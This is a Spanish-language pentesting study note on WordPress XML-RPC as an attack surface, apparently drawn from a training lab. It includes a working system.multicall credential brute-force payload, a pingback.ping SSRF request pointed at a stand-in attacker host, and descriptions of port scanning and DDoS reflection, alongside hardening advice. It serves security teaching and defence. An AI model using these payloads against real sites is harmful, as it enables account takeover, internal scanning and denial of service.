---
tags:
  - Web/Red-Team
  - Web-Services
  - Pentesting/Explotacion
Descripción: "XML-RPC como superficie: enumeración de métodos, la amplificación de system.multicall con su límite real y por qué el hardening habitual no cierra el pingback"
Fecha de actualización: 2026-12-23
Nota previa: "[[04 - Command Injection en Web Services]]"
Nota siguiente: "[[06 - El SOAP vivo de 2026 - WCF, ASMX y la traducción a REST]]"
Area: "[[Web Services.base|Web Services]]"
---

<mark style="background: #ADCCFFA6;">`XML-RPC` es el antepasado de SOAP</mark>: una llamada a procedimiento remoto codificada como un XML mínimo (`<methodCall>` con `<methodName>` y `<params>`) sobre HTTP `POST`. Sin contrato formal, sin tipos complejos y sin cabecera de extensibilidad. Su gran exponente sigue siendo `xmlrpc.php` de WordPress, pero también lo hablan Supervisor, algunos servicios de Odoo y bastante *middleware* industrial.

Que `xmlrpc.php` esté habilitado <mark style="background: #FFB8EBA6;">no es una vulnerabilidad en sí</mark>: lo relevante es **qué métodos expone**. La fuerza bruta de login vía XML-RPC se trata en [[02 - Login y fuerza bruta en WordPress]]; aquí lo vemos como superficie de web service.

# Enumerar los métodos

El protocolo trae su propia introspección. `system.listMethods` es el `__schema` de XML-RPC:

```shell-session
$ curl -s -X POST -d "<methodCall><methodName>system.listMethods</methodName></methodCall>" \
    http://blog.inlanefreight.com/xmlrpc.php
...
<value><string>system.multicall</string></value>
<value><string>system.methodSignature</string></value>
<value><string>pingback.ping</string></value>
<value><string>wp.getUsersBlogs</string></value>
...
```

Y los dos complementos que casi nadie usa: **`system.methodSignature`** devuelve los tipos de los parámetros de un método, y **`system.methodHelp`** su documentación. Entre los tres se reconstruye el contrato completo sin ningún WSDL.

Los métodos que importan: **`wp.getUsersBlogs`** (oráculo de fuerza bruta: autentica y responde distinto según credencial válida), **`system.multicall`** (amplificación) y **`pingback.ping`** (SSRF).

# `system.multicall`: la amplificación, con su límite real

`system.multicall` empaqueta **N llamadas en una sola petición HTTP**. Para el atacante es la primitiva de evasión perfecta: cualquier rate-limit, WAF o detección que cuente **peticiones** ve una, y el servidor ejecuta mil.

```xml
<methodCall><methodName>system.multicall</methodName><params><param><value><array><data>
  <value><struct>
    <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
    <member><name>params</name><value><array><data>
      <value><array><data>
        <value><string>admin</string></value>
        <value><string>Password1</string></value>
      </data></array></value>
    </data></array></value></member>
  </struct></value>
  <!-- ... repetido con cada contraseña ... -->
</data></array></value></param></params></methodCall>
```

¿Cuántas caben? WordPress tiene un tope, y el valor exacto está en el código: `class-IXR-message.php` fija `$element_limit = 30000` y aborta el parseo si `2 * $element_limit < substr_count($this->message, '<')`. <mark style="background: #FF5582A6;">Es decir, el mensaje se rechaza al pasar de **60.000** caracteres `<`</mark>, lo que deja sitio a varios miles de intentos por petición. El límite es configurable por el hook `xmlrpc_element_limit`, y pocos sitios lo tocan.

El patrón es idéntico al [[07 - Abuso de coste - aliasing, batching y DoS|batching de GraphQL]] y a los endpoints `/batch` de REST: <mark style="background: #8000E1A6;">cualquier mecanismo que permita N operaciones por petición rompe todo control que cuente peticiones</mark>.

# `pingback.ping`: el SSRF

Un *pingback* es el comentario automático que WordPress genera al enlazar a otro blog. Si el método está disponible, es una primitiva de SSRF:

```http
POST /xmlrpc.php HTTP/1.1
Host: blog.inlanefreight.com

<methodCall>
<methodName>pingback.ping</methodName>
<params>
  <param><value><string>http://attacker-host.com/</string></value></param>
  <param><value><string>https://blog.inlanefreight.com/2015/10/post/</string></value></param>
</params>
</methodCall>
```

Tres abusos:

- **Revelar la IP de origen** — si la instancia está tras Cloudflare, el pingback hacia un host controlado hace que <mark style="background: #FFB86CA6;">el servidor se conecte saliente y revele su IP real</mark>, saltándose el CDN. Y con ella, el atacante ataca el origen directamente, sin WAF.
- **XSPA (Cross-Site Port Attack)** — apuntarlo al propio servidor o a hosts internos en distintos puertos. Las diferencias de tiempo y de mensaje delatan puertos abiertos y servicios internos: un escaneo por SSRF.
- **Reflexión / DDoS** — invocar `pingback.ping` en muchas instancias WordPress contra un mismo objetivo. La víctima recibe tráfico de cientos de blogs legítimos.

> [!danger]+ El hardening habitual **no** cierra el pingback
> El consejo que circula en todas las guías es `add_filter( 'xmlrpc_enabled', '__return_false' );`. La documentación del propio núcleo de WordPress advierte, verbatim, que no hace lo que su nombre sugiere: *"Contrary to the way it's named, this filter does not control whether XML-RPC is \*fully\* enabled, rather, it only controls whether XML-RPC methods requiring authentication... are enabled"*, y añade que *"the filter does not control whether pingbacks or other custom endpoints that don't require authentication are enabled"*.
>
> <mark style="background: #FF5582A6;">Traducido: ese filtro mata la fuerza bruta y deja el SSRF intacto</mark>. Por eso, en un objetivo "endurecido", `system.listMethods` sigue mereciendo la prueba — y por eso, en el informe, la recomendación correcta no es ese filtro, sino el hook `xmlrpc_methods` para quitar `pingback.ping` o bloquear el fichero en el servidor web.
>
> Verificado el 2026-12-23 contra `wp-includes/class-wp-xmlrpc-server.php`, donde `xmlrpc_enabled` tiene además **`Default true`**: XML-RPC viene activo de fábrica.

# Más allá de WordPress

XML-RPC no es solo de WordPress, y los otros objetivos suelen ser peores:

- **Supervisor** (`supervisord`) expone una interfaz XML-RPC que, si es alcanzable, permite **arrancar procesos arbitrarios**. Es ejecución de comandos por diseño, y aparece en contenedores mal expuestos.
- **Otros CMS y plugins** que implementan el perfil de pingback: la misma primitiva de SSRF.
- **Middleware y equipos industriales**, donde XML-RPC convive con interfaces sin autenticación.

En todos, el procedimiento es el mismo: `system.listMethods` primero, `system.methodSignature` después, y buscar en la lista el método que ejecute, escriba o salga a la red.

# Prevención

- **Bloquear `xmlrpc.php` en el servidor web** si no se usa (un `deny` en nginx/Apache, o un plugin que devuelva `403`). Es lo único que lo cierra del todo.
- Si hace falta: **`xmlrpc_methods`** para quitar `pingback.ping` y los métodos no usados, y **`xmlrpc_element_limit`** a un valor bajo para cortar la amplificación.
- **Rate-limit contando operaciones, no peticiones**, en cualquier endpoint que acepte lotes.
- **Egress controlado** para que el pingback no alcance ni la red interna ni los metadatos cloud.
- En Supervisor y similares: **nunca expuesto**, autenticación obligatoria y escucha en socket Unix en vez de TCP.

Siguiente: dónde vive el SOAP de verdad en 2026 y cómo se reconoce cada variante: [[06 - El SOAP vivo de 2026 - WCF, ASMX y la traducción a REST]].

## Fuentes

- WordPress core, verificado el 2026-12-23: [`wp-includes/class-wp-xmlrpc-server.php`](https://github.com/WordPress/WordPress/blob/master/wp-includes/class-wp-xmlrpc-server.php) (`xmlrpc_enabled` con `Default true` y la advertencia verbatim sobre su alcance real) · [`wp-includes/IXR/class-IXR-message.php`](https://github.com/WordPress/WordPress/blob/master/wp-includes/IXR/class-IXR-message.php) (`$element_limit = 30000` y la comprobación `2 * $element_limit < substr_count(...)`)
- [XML-RPC Specification](http://xmlrpc.com/spec.md) (Dave Winer, 1999) · [XML-RPC Introspection](http://xmlrpc-c.sourceforge.net/introspection.html) (`system.listMethods`, `system.methodSignature`, `system.methodHelp`)
- Supervisor — [XML-RPC API documentation](http://supervisord.org/api.html)
- HTB Academy — *Web Service & API Attacks* (laboratorio de partida)
